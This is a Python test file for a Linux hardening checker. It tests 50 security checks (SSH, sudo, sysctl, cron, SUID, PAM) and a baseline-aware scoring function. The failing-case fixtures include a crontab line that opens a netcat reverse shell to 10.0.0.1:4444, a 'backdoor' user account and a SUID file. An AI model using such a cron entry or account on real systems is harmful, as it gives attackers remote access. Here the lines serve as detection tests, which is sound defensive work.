import stat
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
AGENT_DIR = ROOT / "agent"
if str(AGENT_DIR) not in sys.path:
    sys.path.insert(0, str(AGENT_DIR))

import checks as checks_pkg  # noqa: E402
import runner  # noqa: E402
import scoring  # noqa: E402


def _write_file(base: Path, rel: str, content: str) -> Path:
    target = base / rel.lstrip("/")
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(content, encoding="utf-8")
    return target


def test_list_checks_sorted_by_order_index():
    loaded = checks_pkg.list_checks()
    assert len(loaded) == 50
    orders = [c.order_index for c in loaded]
    assert orders == list(range(1, 51))


def test_ssh_root_login(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "ssh_root_login")

    _write_file(tmp_path, "etc/ssh/sshd_config", "PermitRootLogin yes\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "etc/ssh/sshd_config", "PermitRootLogin no\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_ssh_password_auth(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "ssh_password_auth")

    _write_file(tmp_path, "etc/ssh/sshd_config", "PasswordAuthentication yes\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "etc/ssh/sshd_config", "PasswordAuthentication no\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_firewall_enabled(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "firewall_enabled")

    res_fail = chk.run(
        {
            "fs_root": str(tmp_path),
            "cmd_runner": lambda cmd: "Status: inactive" if cmd[0] == "ufw" else "",
        }
    )
    assert res_fail["passed"] is False

    res_pass = chk.run(
        {
            "fs_root": str(tmp_path),
            "cmd_runner": lambda cmd: "Status: active" if cmd[0] == "ufw" else "",
        }
    )
    assert res_pass["passed"] is True


def test_rogue_user_removed(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "rogue_user_removed")

    _write_file(
        tmp_path,
        "etc/passwd",
        "root:x:0:0:root:/root:/bin/bash\nbackdoor:x:1001:1001::/home/backdoor:/bin/sh\n",
    )
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_sudoers_secure_path(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "sudoers_secure_path")

    _write_file(tmp_path, "etc/sudoers", "# Defaults secure_path=\"/usr/bin\"\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(
        tmp_path,
        "etc/sudoers",
        'Defaults env_reset, secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"\n',
    )
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_world_writable_files(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "world_writable_files")
    f = _write_file(tmp_path, "etc/test.conf", "data\n")

    res_fail = chk.run(
        {
            "fs_root": str(tmp_path),
            "mock_modes": {str(f): stat.S_IFREG | 0o666},
        }
    )
    assert res_fail["passed"] is False

    res_pass = chk.run(
        {
            "fs_root": str(tmp_path),
            "mock_modes": {str(f): stat.S_IFREG | 0o644},
        }
    )
    assert res_pass["passed"] is True


def test_ssh_port_changed(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "ssh_port_changed")

    _write_file(tmp_path, "etc/ssh/sshd_config", "Port 22\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "etc/ssh/sshd_config", "Port 2222\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_cron_clean(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "cron_clean")

    _write_file(tmp_path, "etc/crontab", "* * * * * root nc -e /bin/sh 10.0.0.1 4444\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "etc/crontab", "0 3 * * * root /usr/bin/apt-get update\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_suid_clean(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "suid_clean")
    f = _write_file(tmp_path, "tmp/evil", "bin\n")

    res_fail = chk.run(
        {
            "fs_root": str(tmp_path),
            "mock_modes": {str(f): stat.S_IFREG | stat.S_ISUID | 0o755},
        }
    )
    assert res_fail["passed"] is False

    res_pass = chk.run(
        {
            "fs_root": str(tmp_path),
            "mock_modes": {str(f): stat.S_IFREG | 0o755},
        }
    )
    assert res_pass["passed"] is True


def test_sysctl_hardening(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "sysctl_hardening")

    _write_file(tmp_path, "proc/sys/net/ipv4/ip_forward", "1\n")
    _write_file(tmp_path, "proc/sys/kernel/randomize_va_space", "0\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "proc/sys/net/ipv4/ip_forward", "0\n")
    _write_file(tmp_path, "proc/sys/kernel/randomize_va_space", "2\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_runner_executes_all_checks(tmp_path: Path):
    _write_file(
        tmp_path,
        "etc/ssh/sshd_config",
        "PermitRootLogin no\nPasswordAuthentication no\nPort 2222\n",
    )
    _write_file(tmp_path, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
    _write_file(tmp_path, "etc/sudoers", 'Defaults secure_path="/usr/sbin:/usr/bin"\n')
    _write_file(tmp_path, "etc/crontab", "0 3 * * * root echo ok\n")
    _write_file(tmp_path, "proc/sys/net/ipv4/ip_forward", "0\n")
    _write_file(tmp_path, "proc/sys/kernel/randomize_va_space", "2\n")

    loaded = runner.load_checks(str(AGENT_DIR / "checks"))
    assert len(loaded) == 50

    mock_modes = {
        str(p): stat.S_IFREG | 0o644
        for p in tmp_path.rglob("*")
        if p.is_file()
    }
    ctx = {
        "fs_root": str(tmp_path),
        "mock_modes": mock_modes,
        "cmd_runner": lambda cmd: "Status: active" if cmd[0] == "ufw" else "",
    }
    results = runner.run_all(loaded, ctx)
    assert len(results) == 50
    by_code = {r["check_code"]: r for r in results}
    assert by_code["ssh_root_login"]["passed"] is True
    assert by_code["sysctl_hardening"]["passed"] is True


def test_scoring_function():
    baseline = {
        "checks": {
            "ssh_root_login": False,
            "ssh_password_auth": True,
            "ssh_port_changed": False,
        }
    }
    results = [
        {"check_code": "ssh_root_login", "passed": True, "points": 10},
        {"check_code": "ssh_password_auth", "passed": True, "points": 10},
        {"check_code": "ssh_port_changed", "passed": True, "points": 20},
    ]
    # ssh_password_auth was already True at start -> ineligible -> 10 + 20 = 30
    assert scoring.compute_score(results, baseline) == 30


def test_checks_11_to_30(tmp_path: Path):
    # 11. root_password_locked
    _write_file(tmp_path, "etc/shadow", "root:!*:19000:0:99999:7:::\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "root_password_locked").run({"fs_root": str(tmp_path)})["passed"] is True

    # 12. uid_zero_users
    _write_file(tmp_path, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "uid_zero_users").run({"fs_root": str(tmp_path)})["passed"] is True

    # 13. password_policy
    _write_file(tmp_path, "etc/security/pwquality.conf", "minlen = 14\n")
    _write_file(tmp_path, "etc/pam.d/common-password", "password requisite pam_pwquality.so retry=3\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "password_policy").run({"fs_root": str(tmp_path)})["passed"] is True

    # 14. account_lockout
    _write_file(tmp_path, "etc/security/faillock.conf", "deny = 5\n")
    _write_file(tmp_path, "etc/pam.d/common-auth", "auth required pam_faillock.so\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "account_lockout").run({"fs_root": str(tmp_path)})["passed"] is True

    # 15. umask_hardened
    _write_file(tmp_path, "etc/profile", "umask 027\n")
    _write_file(tmp_path, "etc/login.defs", "UMASK 027\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "umask_hardened").run({"fs_root": str(tmp_path)})["passed"] is True

    # 16, 17, 18, 20 sshd directives
    _write_file(
        tmp_path,
        "etc/ssh/sshd_config",
        "MaxAuthTries 3\nLoginGraceTime 30\nAllowUsers admin\nBanner /etc/issue.net\n",
    )
    _write_file(tmp_path, "etc/issue.net", "Authorized access only.\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "ssh_max_auth_tries").run({"fs_root": str(tmp_path)})["passed"] is True
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "ssh_grace_time").run({"fs_root": str(tmp_path)})["passed"] is True
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "ssh_allow_users").run({"fs_root": str(tmp_path)})["passed"] is True
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "ssh_banner").run({"fs_root": str(tmp_path)})["passed"] is True

    # 19. authorized_keys_secure
    ak = _write_file(tmp_path, "root/.ssh/authorized_keys", "ssh-ed25519 AAAA\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "authorized_keys_secure").run(
        {"fs_root": str(tmp_path), "mock_modes": {str(ak): stat.S_IFREG | 0o600}}
    )["passed"] is True

    # 21. unused_services_disabled
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "unused_services_disabled").run(
        {"cmd_runner": lambda cmd: "inactive"}
    )["passed"] is True

    # 22. auditd_enabled
    _write_file(tmp_path, "etc/audit/rules.d/hardening.rules", "-w /etc/passwd -p wa\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "auditd_enabled").run(
        {"fs_root": str(tmp_path), "cmd_runner": lambda cmd: "active"}
    )["passed"] is True

    # 23. logrotate_configured
    _write_file(tmp_path, "etc/logrotate.conf", "weekly\nrotate 4\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "logrotate_configured").run(
        {"fs_root": str(tmp_path), "cmd_runner": lambda cmd: "reading config file"}
    )["passed"] is True

    # 24. syslog_remote
    _write_file(tmp_path, "etc/rsyslog.d/50-remote.conf", "*.* @@10.0.0.10:514\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "syslog_remote").run({"fs_root": str(tmp_path)})["passed"] is True

    # 25. pam_cracklib
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "pam_cracklib").run({"fs_root": str(tmp_path)})["passed"] is True

    # 26. no_empty_passwords
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "no_empty_passwords").run({"fs_root": str(tmp_path)})["passed"] is True

    # 27. privileged_groups_clean
    _write_file(tmp_path, "etc/group", "sudo:x:27:root\nwheel:x:10:\nadm:x:4:\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "privileged_groups_clean").run({"fs_root": str(tmp_path)})["passed"] is True

    # 28 & 29. sudoers_nopasswd & sudo_logging
    _write_file(tmp_path, "etc/sudoers", 'Defaults logfile="/var/log/sudo.log"\n')
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "sudoers_nopasswd").run({"fs_root": str(tmp_path)})["passed"] is True
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "sudo_logging").run({"fs_root": str(tmp_path)})["passed"] is True

    # 30. secure_tty
    _write_file(tmp_path, "etc/securetty", "console\ntty1\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "secure_tty").run({"fs_root": str(tmp_path)})["passed"] is True


def test_checks_31_to_50(tmp_path: Path):
    # 31. apparmor_enforcing
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "apparmor_enforcing").run(
        {"cmd_runner": lambda cmd: "12 profiles are in enforce mode."}
    )["passed"] is True

    # 32. kernel_modules_blacklist
    _write_file(
        tmp_path,
        "etc/modprobe.d/hardening.conf",
        "install cramfs /bin/true\ninstall freevxfs /bin/true\ninstall jffs2 /bin/true\n",
    )
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "kernel_modules_blacklist").run({"fs_root": str(tmp_path)})["passed"] is True

    # 33-38 sysctl checks
    _write_file(tmp_path, "proc/sys/fs/suid_dumpable", "0\n")
    _write_file(tmp_path, "proc/sys/kernel/randomize_va_space", "2\n")
    _write_file(tmp_path, "proc/sys/net/ipv6/conf/all/disable_ipv6", "1\n")
    _write_file(tmp_path, "proc/sys/net/ipv4/tcp_syncookies", "1\n")
    _write_file(tmp_path, "proc/sys/net/ipv4/conf/all/accept_redirects", "0\n")
    _write_file(tmp_path, "proc/sys/net/ipv4/conf/default/accept_redirects", "0\n")
    _write_file(tmp_path, "proc/sys/net/ipv4/conf/all/accept_source_route", "0\n")
    _write_file(tmp_path, "proc/sys/net/ipv4/conf/default/accept_source_route", "0\n")
    for code in (
        "core_dump_disabled",
        "aslr_enabled",
        "ipv6_hardened",
        "tcp_syncookies",
        "icmp_redirect_disabled",
        "source_routing_disabled",
    ):
        assert checks_pkg.load_check(AGENT_DIR / "checks" / code).run({"fs_root": str(tmp_path)})["passed"] is True

    # 39, 40, 47, 48 sshd crypto & forwarding
    _write_file(
        tmp_path,
        "etc/ssh/sshd_config",
        "Ciphers chacha20-poly1305@openssh.com,aes256-gcm@openssh.com\n"
        "MACs hmac-sha2-512-etm@openssh.com\n"
        "X11Forwarding no\n"
        "AllowAgentForwarding no\n",
    )
    for code in ("ssh_ciphers_hardened", "ssh_mac_hardened", "ssh_x11_disabled", "ssh_agent_disabled"):
        assert checks_pkg.load_check(AGENT_DIR / "checks" / code).run({"fs_root": str(tmp_path)})["passed"] is True

    # 41. root_shell_timeout
    _write_file(tmp_path, "etc/profile.d/timeout.sh", "readonly TMOUT=600\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "root_shell_timeout").run({"fs_root": str(tmp_path)})["passed"] is True

    # 42. bash_history_secure
    _write_file(tmp_path, "etc/profile", "HISTCONTROL=ignoreboth\n")
    bh = _write_file(tmp_path, "root/.bash_history", "ls\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "bash_history_secure").run(
        {"fs_root": str(tmp_path), "mock_modes": {str(bh): stat.S_IFREG | 0o600}}
    )["passed"] is True

    # 43. ssh_key_permissions
    key_f = _write_file(tmp_path, "root/.ssh/id_ed25519", "KEY\n")
    ssh_d = key_f.parent
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "ssh_key_permissions").run(
        {
            "fs_root": str(tmp_path),
            "mock_modes": {
                str(ssh_d): stat.S_IFDIR | 0o700,
                str(key_f): stat.S_IFREG | 0o600,
            },
        }
    )["passed"] is True

    # 44. file_integrity_check
    _write_file(tmp_path, "usr/bin/aide", "bin\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "file_integrity_check").run({"fs_root": str(tmp_path)})["passed"] is True

    # 45. sysctl_persistent
    _write_file(tmp_path, "etc/sysctl.d/99-hardening.conf", "kernel.randomize_va_space = 2\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "sysctl_persistent").run({"fs_root": str(tmp_path)})["passed"] is True

    # 46. pam_password_history
    _write_file(tmp_path, "etc/pam.d/common-password", "password required pam_pwhistory.so remember=5\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "pam_password_history").run({"fs_root": str(tmp_path)})["passed"] is True

    # 49. time_sync_enabled
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "time_sync_enabled").run(
        {"cmd_runner": lambda cmd: "active" if "chrony" in cmd else "inactive"}
    )["passed"] is True

    # 50. boot_loader_secure
    _write_file(tmp_path, "etc/default/grub", 'GRUB_DISABLE_RECOVERY="true"\n')
    _write_file(tmp_path, "etc/grub.d/40_custom", "password_pbkdf2 root grub.pbkdf2.sha512.10000.ABC\n")
    assert checks_pkg.load_check(AGENT_DIR / "checks" / "boot_loader_secure").run({"fs_root": str(tmp_path)})["passed"] is True
